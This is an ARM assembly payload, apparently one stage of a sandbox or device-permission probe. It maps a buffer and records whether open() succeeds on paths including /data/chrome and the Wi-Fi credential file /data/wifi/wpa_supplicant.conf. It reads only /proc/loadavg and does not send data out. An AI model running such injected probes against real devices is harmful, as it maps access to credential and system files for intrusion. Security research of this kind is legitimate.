.arm
.syntax unified
.global _start
@ s8: NO execve. Characterize open()/read() precisely with errno capture.
@   arm EABI raw syscall returns -errno in r0 (no errno var). So:
@   18 = open("/proc/loadavg",0)          expect fd>=3 if allowed, -EPERM(-1) if denied
@   1c = read(fd0,buf,32) len (only if 18>=0)
@   20 = *(u32*)buf (loadavg text)
@   24 = open("/data",O_RDONLY|O_DIRECTORY)
@   28 = open("/data/chrome",O_RDONLY|O_DIRECTORY)
@   2c = open("/data/wifi/wpa_supplicant.conf",0)
@   30 = open("/etc/hostname",0) (root-readable world)
@   34 = open("/proc/self/status",0)
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #0
1:  str r3, [r11, r2]
    add r2, r2, #4
    cmp r2, #0x40
    bne 1b
    adr r0, p_load
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x18]
    cmp r0, #0
    blt nx1
    mov r4, r0
    mov r0, r4
    add r1, r11, #0x60
    mov r2, #0x20
    mov r7, #3
    svc #0
    str r0, [r11, #0x1c]
    ldr r3, [r11, #0x60]
    str r3, [r11, #0x20]
nx1:
    adr r0, p_data
    movw r1, #0
    movt r1, #0x1
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x24]
    adr r0, p_dchr
    movw r1, #0
    movt r1, #0x1
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x28]
    adr r0, p_wpa
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x2c]
    adr r0, p_etc
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x30]
    adr r0, p_pss
    mov r1, #0
    mov r2, #0
    mov r7, #5
    svc #0
    str r0, [r11, #0x34]
    mov r0, r11
    pop {r4-r11, pc}
p_load: .asciz "/proc/loadavg"
p_data: .asciz "/data"
p_dchr: .asciz "/data/chrome"
p_wpa:  .asciz "/data/wifi/wpa_supplicant.conf"
p_etc:  .asciz "/etc/hostname"
p_pss:  .asciz "/proc/self/status"
